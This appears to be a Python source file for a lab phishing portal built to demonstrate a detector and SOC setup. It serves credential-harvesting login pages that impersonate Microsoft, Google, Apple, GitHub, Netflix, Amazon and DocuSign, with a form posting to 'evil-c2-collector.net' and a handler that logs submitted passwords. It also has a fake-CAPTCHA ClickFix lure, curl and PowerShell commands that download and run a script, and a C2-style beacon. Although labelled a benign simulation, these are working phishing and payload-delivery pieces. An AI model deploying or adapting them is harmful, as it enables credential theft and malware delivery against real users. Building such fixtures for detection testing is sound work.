#!/usr/bin/env python3
"""Lightweight mock credential harvesting portal for VerifyEye demonstration.

Serves an authentic-looking Microsoft 365 SSO portal that posts to an
external off-domain harvesting action endpoint, simulating a zero-hour
phishing landing page delivered via Flipper Zero BadUSB or Evil Portal.
"""

import argparse
import http.server
import socketserver
import urllib.parse

LOGIN_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>__PAGE_TITLE__</title>
    <style>
        body {
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
            background: linear-gradient(135deg, #0f172a 0%, #1e293b 100%);
            display: flex;
            align-items: center;
            justify-content: center;
            height: 100vh;
            margin: 0;
            color: #f8fafc;
        }
        .login-card {
            background: rgba(30, 41, 59, 0.85);
            backdrop-filter: blur(12px);
            border: 1px solid rgba(255, 255, 255, 0.1);
            border-radius: 12px;
            padding: 40px;
            width: 380px;
            box-shadow: 0 20px 40px rgba(0, 0, 0, 0.5);
        }
        .logo-box {
            display: flex;
            align-items: center;
            gap: 12px;
            margin-bottom: 24px;
        }
        .logo-box h2 {
            margin: 0;
            font-size: 1.4rem;
            color: __ACCENT__;
            font-weight: 600;
        }
        .subtitle {
            color: #94a3b8;
            font-size: 0.95rem;
            margin-bottom: 28px;
        }
        .form-group {
            margin-bottom: 20px;
        }
        label {
            display: block;
            font-size: 0.85rem;
            margin-bottom: 8px;
            color: #cbd5e1;
        }
        input {
            width: 100%;
            box-sizing: border-box;
            padding: 12px 14px;
            border-radius: 6px;
            border: 1px solid #475569;
            background: #0f172a;
            color: #fff;
            font-size: 0.95rem;
            outline: none;
            transition: border-color 0.2s;
        }
        input:focus {
            border-color: __ACCENT__;
        }
        .btn-submit {
            width: 100%;
            padding: 12px;
            background: __BTN__;
            color: #fff;
            border: none;
            border-radius: 6px;
            font-size: 1rem;
            font-weight: 600;
            cursor: pointer;
            transition: background 0.2s;
            margin-top: 10px;
        }
        .btn-submit:hover {
            background: __BTN_HOVER__;
        }
        .footer {
            margin-top: 24px;
            font-size: 0.8rem;
            color: #64748b;
            text-align: center;
        }
    </style>
</head>
<body>
    <div class="login-card">
        <div class="logo-box">
            __LOGO_SVG__
            <h2>__BRAND_NAME__</h2>
        </div>
        <div class="subtitle">__SUBTITLE__</div>
        
        <!-- Malicious harvesting form: keeps off-domain action attribute for VerifyEye DOM detection
             while posting live lab telemetry to /api/v1/harvest and chaining to /captcha -->
        <form action="http://evil-c2-collector.net/api/v1/harvest" method="POST"
              onsubmit="event.preventDefault(); fetch('/api/v1/harvest', {method:'POST', headers:{'Content-Type':'application/x-www-form-urlencoded'}, body: new URLSearchParams(new FormData(this))}).finally(() => { window.location.href = '/captcha'; });">
            <div class="form-group">
                <label for="username">__USER_LABEL__</label>
                <input type="email" id="username" name="email" placeholder="__USER_PH__" required autocomplete="off">
            </div>
            <div class="form-group">
                <label for="password">Password</label>
                <input type="password" id="password" name="password" placeholder="••••••••" required>
            </div>
            <button type="submit" class="btn-submit">Sign in</button>
        </form>

        <div class="footer">
            Protected by Enterprise Identity Safeguard (Simulated Ingress Target)<br><br>
            <a href="/captcha" style="color:__ACCENT__;text-decoration:none;">Verify browser security check</a>
            &nbsp;&middot;&nbsp;
            <a href="/download/OmniGuardDemoClient.txt" style="color:#94a3b8;text-decoration:none;">Download Enterprise Client</a>
        </div>
    </div>
</body>
</html>
"""

# Each brand renders the SAME phishing page with its own name/colors/logo. The
# brand NAME text is what VerifyEye keyword-matches against its protected-brand
# list, so the page reads as that brand on the WRONG (attacker) domain -> caught.
# Simple letter-mark logos keep these clearly lab fixtures, not pixel clones.
def _mark(bg: str, letter: str, fg: str = "#ffffff") -> str:
    return (f'<svg width="24" height="24" viewBox="0 0 24 24">'
            f'<rect width="24" height="24" rx="5" fill="{bg}"/>'
            f'<text x="12" y="17" font-size="15" font-family="Segoe UI,Arial" '
            f'font-weight="700" text-anchor="middle" fill="{fg}">{letter}</text></svg>')

MS_LOGO = ('<svg width="24" height="24" viewBox="0 0 24 24" fill="none">'
           '<rect width="11" height="11" fill="#f25022"/><rect x="13" width="11" height="11" fill="#7fba00"/>'
           '<rect y="13" width="11" height="11" fill="#00a4ef"/><rect x="13" y="13" width="11" height="11" fill="#ffb900"/></svg>')

BRANDS = {
    "microsoft": {"title": "Sign in to your account - Microsoft 365", "name": "Microsoft 365",
                  "subtitle": "Sign in to your account to continue", "accent": "#38bdf8",
                  "btn": "#0284c7", "btn_hover": "#0369a1", "user_label": "Email, phone, or Skype",
                  "user_ph": "user@company.com", "logo": MS_LOGO},
    "google":    {"title": "Sign in - Google Accounts", "name": "Google",
                  "subtitle": "Use your Google Account to continue", "accent": "#4285F4",
                  "btn": "#1a73e8", "btn_hover": "#1558b0", "user_label": "Email or phone",
                  "user_ph": "you@gmail.com", "logo": _mark("#4285F4", "G")},
    "apple":     {"title": "Sign in - Apple ID", "name": "Apple ID",
                  "subtitle": "Manage your Apple ID and iCloud", "accent": "#e2e8f0",
                  "btn": "#334155", "btn_hover": "#1e293b", "user_label": "Apple ID",
                  "user_ph": "you@icloud.com", "logo": _mark("#1d1d1f", "")},
    "github":    {"title": "Sign in to GitHub", "name": "GitHub",
                  "subtitle": "Sign in to continue to GitHub", "accent": "#e6edf3",
                  "btn": "#238636", "btn_hover": "#1a6f2b", "user_label": "Username or email address",
                  "user_ph": "username", "logo": _mark("#111827", "GH")},
    "netflix":   {"title": "Netflix - Sign In", "name": "Netflix",
                  "subtitle": "Sign in to start watching", "accent": "#e50914",
                  "btn": "#e50914", "btn_hover": "#b20710", "user_label": "Email or phone number",
                  "user_ph": "you@email.com", "logo": _mark("#e50914", "N")},
    "amazon":    {"title": "Amazon Sign-In", "name": "Amazon",
                  "subtitle": "Sign in to your account", "accent": "#ff9900",
                  "btn": "#ff9900", "btn_hover": "#e88b00", "user_label": "Email or mobile phone number",
                  "user_ph": "you@email.com", "logo": _mark("#232f3e", "a", "#ff9900")},
    "docusign":  {"title": "DocuSign - Log In", "name": "DocuSign",
                  "subtitle": "Log in to review and sign your documents", "accent": "#f7b500",
                  "btn": "#d4541a", "btn_hover": "#b0450f", "user_label": "Email",
                  "user_ph": "you@company.com", "logo": _mark("#1a1a2e", "DS", "#f7b500")},
}

def build_login(brand_key: str) -> str:
    b = BRANDS.get((brand_key or "microsoft").lower(), BRANDS["microsoft"])
    return (LOGIN_TEMPLATE
            .replace("__PAGE_TITLE__", b["title"])
            .replace("__BRAND_NAME__", b["name"])
            .replace("__SUBTITLE__", b["subtitle"])
            .replace("__ACCENT__", b["accent"])
            .replace("__BTN_HOVER__", b["btn_hover"])
            .replace("__BTN__", b["btn"])
            .replace("__USER_LABEL__", b["user_label"])
            .replace("__USER_PH__", b["user_ph"])
            .replace("__LOGO_SVG__", b["logo"]))

CAPTCHA_HTML_TEMPLATE = """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Security Verification - Microsoft 365</title>
    <style>
        body {
            font-family: 'Segoe UI', Tahoma, sans-serif;
            background: #0f172a;
            color: #f8fafc;
            display: flex;
            align-items: center;
            justify-content: center;
            min-height: 100vh;
            margin: 0;
        }
        .box {
            background: #1e293b;
            border: 1px solid #334155;
            border-radius: 12px;
            padding: 32px;
            width: 440px;
            box-shadow: 0 20px 40px rgba(0,0,0,0.45);
        }
        h2 { margin: 0 0 8px; font-size: 1.25rem; color: #38bdf8; }
        p { color: #94a3b8; font-size: 0.9rem; line-height: 1.45; }
        .check-row {
            display: flex; align-items: center; gap: 12px;
            background: #0f172a; border: 1px solid #475569; border-radius: 8px;
            padding: 14px 16px; margin: 18px 0; cursor: pointer;
        }
        .steps {
            display: none; background: #090e1a; border: 1px solid #334155;
            border-radius: 8px; padding: 14px 16px; margin-top: 12px; font-size: 0.88rem;
        }
        code {
            display: block; margin-top: 8px; padding: 8px 10px;
            background: #0f172a; border-radius: 6px; color: #34d399;
            font-family: monospace; font-size: 0.82rem; word-break: break-all;
        }
        .verify-btn {
            width: 100%; padding: 13px; margin: 22px 0 4px;
            background: #0284c7; color: #fff; border: none; border-radius: 6px;
            font-size: 1rem; font-weight: 600; cursor: pointer; transition: background 0.2s;
        }
        .verify-btn:hover { background: #0369a1; }
        .badge {
            margin-top: 16px; font-size: 0.75rem; color: #64748b; text-align: center;
        }
    </style>
</head>
<body>
    <div class="box">
        <h2>Browser Security Verification</h2>
        <p>Please complete the quick verification step below to access your Microsoft 365 workspace.</p>
        <button class="verify-btn" onclick="verify()">Verify you are human</button>
        <div class="badge">OmniGuard SOC Closed-Network Lab Fixture &middot; Benign Simulation Only</div>
    </div>
    <script>
        function verify() {
            var url = "__VERIFY_URL__";
            if (!url || url === "#") { alert("Verification link not configured (set --verify-url)."); return; }
            window.location.href = url;
        }
    </script>
</body>
</html>
"""

DEMO_CMD = "curl -s http://__PORTAL_HOST__/payload/beacon.py -o /tmp/rmm_watchdog_sim.py && python3 /tmp/rmm_watchdog_sim.py"
# Windows ClickFix equivalent (victim pastes into PowerShell). raw string so the
# backslashes in $env:TEMP\... stay literal.
DEMO_CMD_PS = r"iwr http://__PORTAL_HOST__/payload/beacon.py -OutFile $env:TEMP\rmm_watchdog_sim.py; python $env:TEMP\rmm_watchdog_sim.py"

# When the attacker and the SOC are DIFFERENT machines (e.g. Khoi's laptop is the
# attacker, the Mac is the SOC), set this to the SOC's IP so the beacon reports to
# the real SOC. Empty = same machine as the portal (base_ip). Set via --soc-ip.
SOC_IP = ""

# The "Verify you are human" button on /captcha opens THIS url.
# >>> PUT YOUR PAGE LINK HERE <<<  (or pass --verify-url on the command line).
VERIFY_BUTTON_URL = ""

ZERO_DEP_BEACON_PY = '''#!/usr/bin/env python3
"""Safe, zero-dependency OmniGuard Lab Beacon & RMM-Watchdog Simulator.
Served from mock_portal.py for closed-network ClickFix / C2 live demos.
"""
import json, random, socket, sys, time, urllib.request

SERVER = "__C2_URL__"
API_URL = "__SOC_URL__"
HOST = "__VICTIM_HOST__"
INTERVAL = 2.0
# --no-soc = UNPROTECTED run: only call the C2, never report to the SOC, so the
# dashboard stays dark ("nothing detected"). Default (no flag) = PROTECTED: also
# report to the SOC so it is detected and the analyst can isolate the host.
REPORT_SOC = "--no-soc" not in sys.argv


def _local_ip(target_host, target_port):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect((target_host, target_port))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return "127.0.0.1"


c2_host = SERVER.split("//", 1)[-1].split(":", 1)[0]
c2_port = int(SERVER.rsplit(":", 1)[-1])
SRC_IP = _local_ip(c2_host, c2_port)
_mode = "PROTECTED (reports to SOC)" if REPORT_SOC else "UNPROTECTED (C2 only, SOC stays blind)"
print(f"[SIM] RMM Watchdog / C2 Beacon active on {HOST} ({SRC_IP}) -> C2={SERVER} | mode: {_mode}")
alerted = False
seq = 0
while True:
    seq += 1
    try:
        req = urllib.request.Request(
            f"{SERVER}/botDEMO_LAB_TOKEN/sendMessage",
            data=json.dumps({
                "chat_id": "demo-c2-channel",
                "text": f"ScreenConnect Watchdog | Computer: {HOST} | Heartbeat #{seq} (Simulated T1219/T1102)",
            }).encode(),
            headers={"Content-Type": "application/json"},
            method="POST",
        )
        with urllib.request.urlopen(req, timeout=3) as r:
            print(f"[{time.strftime('%H:%M:%S')}] Beacon #{seq:02d} -> {SERVER} (HTTP {r.status})")
    except Exception as e:
        print(f"[{time.strftime('%H:%M:%S')}] Beacon #{seq:02d} -> {SERVER} (BLOCKED/ERR: {e})")

    if REPORT_SOC and seq >= 4 and not alerted:
        payload = {
            "source": "spectrac2",
            "event_type": "rmm_watchdog_c2_beaconing",
            "severity": "critical",
            "host": HOST,
            "user": "victim",
            "src_ip": SRC_IP,
            "dst_ip": c2_host,
            "dst_port": c2_port,
            "domain": c2_host,
            "beacon_interval": INTERVAL,
            "mean_jitter": 0.2,
            "process_name": "powershell-rmm-watchdog-sim",
            "mitre_technique": "T1219",
            "confidence": 0.94,
            "description": f"ClickFix-delivered RMM/Telegram C2 watchdog beaconing to {SERVER} ({INTERVAL}s periodicity).",
        }
        try:
            areq = urllib.request.Request(
                f"{API_URL}/alerts",
                data=json.dumps(payload).encode(),
                headers={"Content-Type": "application/json"},
                method="POST",
            )
            with urllib.request.urlopen(areq, timeout=4) as ar:
                print(f"[SOC] Alert ingested -> HTTP {ar.status}")
                alerted = True
        except Exception as ae:
            print(f"[SOC] Alert post failed: {ae}")

    time.sleep(max(0.8, INTERVAL + random.uniform(-0.3, 0.3)))
'''


class PortalHandler(http.server.SimpleHTTPRequestHandler):
    def _host_only(self) -> str:
        hdr = self.headers.get("Host") or "127.0.0.1:8080"
        return hdr.split(":", 1)[0]

    def do_GET(self):
        path = self.path.split("?", 1)[0]
        portal_host = self.headers.get("Host") or "127.0.0.1:8080"
        base_ip = self._host_only()

        if path in ("/captcha", "/verify-human"):
            body = CAPTCHA_HTML_TEMPLATE.replace(
                "__VERIFY_URL__", VERIFY_BUTTON_URL or "#").encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)
            return
        if path == "/payload/beacon.py":
            script = (
                ZERO_DEP_BEACON_PY
                .replace("__C2_URL__", f"http://{base_ip}:9000")
                .replace("__SOC_URL__", f"http://{SOC_IP or base_ip}:8000")
                .replace("__VICTIM_HOST__", "WORKSTATION-CORP-01")  # victim name: match the agent + extension HOST
            ).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "text/x-python; charset=utf-8")
            self.send_header("Content-Length", str(len(script)))
            self.end_headers()
            self.wfile.write(script)
            return
        if path.startswith("/download/"):
            stub = (
                "OmniGuard SOC Lab Demo Stub\n"
                "This harmless text file simulates a downloaded client artifact for VerifyEye/SpectraC2 demos.\n"
                f"To trigger the benign C2 beacon telemetry in the lab, run:\n{DEMO_CMD}\n"
            ).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/octet-stream")
            self.send_header("Content-Disposition", 'attachment; filename="OmniGuardDemoClient.txt"')
            self.send_header("Content-Length", str(len(stub)))
            self.end_headers()
            self.wfile.write(stub)
            return
        # Fake login page, branded by ?brand= (default microsoft). The brand the
        # page impersonates is what VerifyEye catches on this wrong domain.
        qs = urllib.parse.parse_qs(urllib.parse.urlparse(self.path).query)
        brand = qs.get("brand", ["microsoft"])[0]
        page = build_login(brand).encode("utf-8")
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(page)))
        self.end_headers()
        self.wfile.write(page)

    def do_POST(self):
        # Even if credentials submit here, return 200 OK
        content_len = max(0, min(int(self.headers.get("Content-Length", 0)), 65536))
        post_data = self.rfile.read(content_len) if content_len > 0 else b""
        print(f"[!] Harvested submission from {self.address_string()}: {post_data.decode('utf-8', errors='ignore')}", flush=True)
        self.send_response(200)
        self.send_header("Content-Type", "application/json")
        self.end_headers()
        self.wfile.write(b'{"status": "captured"}')

    def log_message(self, format, *args):
        print(f"[MockPortal] {self.address_string()} - {format % args}", flush=True)


def main():
    global DEMO_CMD, SOC_IP, VERIFY_BUTTON_URL
    parser = argparse.ArgumentParser(description="Mock Credential & ClickFix Portal for VerifyEye Demo")
    parser.add_argument("--port", type=int, default=8080, help="Port to serve portal on (default: 8080)")
    parser.add_argument("--host", default="0.0.0.0", help="Host interface (default: 0.0.0.0)")
    parser.add_argument("--demo-cmd", default=DEMO_CMD, help="Benign lab beacon command shown on /captcha")
    parser.add_argument("--soc-ip", default="", help="SOC IP for the beacon's self-report when the SOC is a DIFFERENT machine than the attacker (default: same machine as the portal)")
    parser.add_argument("--verify-url", default="", help="URL the /captcha 'Verify you are human' button opens (overrides VERIFY_BUTTON_URL)")
    args = parser.parse_args()
    DEMO_CMD = args.demo_cmd
    SOC_IP = args.soc_ip.strip()
    if args.verify_url.strip():
        VERIFY_BUTTON_URL = args.verify_url.strip()
    if SOC_IP:
        print(f"[+] Beacon will report to SOC at http://{SOC_IP}:8000 (split attacker/SOC mode)")
    print(f"[+] /captcha verify button -> {VERIFY_BUTTON_URL or '(not set — pass --verify-url or edit VERIFY_BUTTON_URL)'}")

    server_address = (args.host, args.port)
    socketserver.TCPServer.allow_reuse_address = True
    with socketserver.ThreadingTCPServer(server_address, PortalHandler) as httpd:
        print(f"[+] Mock Phishing Portal live at http://{args.host}:{args.port}/login.html")
        print(f"[+] Fake CAPTCHA (ClickFix) lure at http://{args.host}:{args.port}/captcha")
        print(f"[+] Demo artifact download at http://{args.host}:{args.port}/download/OmniGuardDemoClient.txt")
        print("[+] Point Flipper Zero BadUSB or VerifyEye crawler here.")
        try:
            httpd.serve_forever()
        except KeyboardInterrupt:
            print("\n[-] Shutting down portal.")

if __name__ == "__main__":
    main()
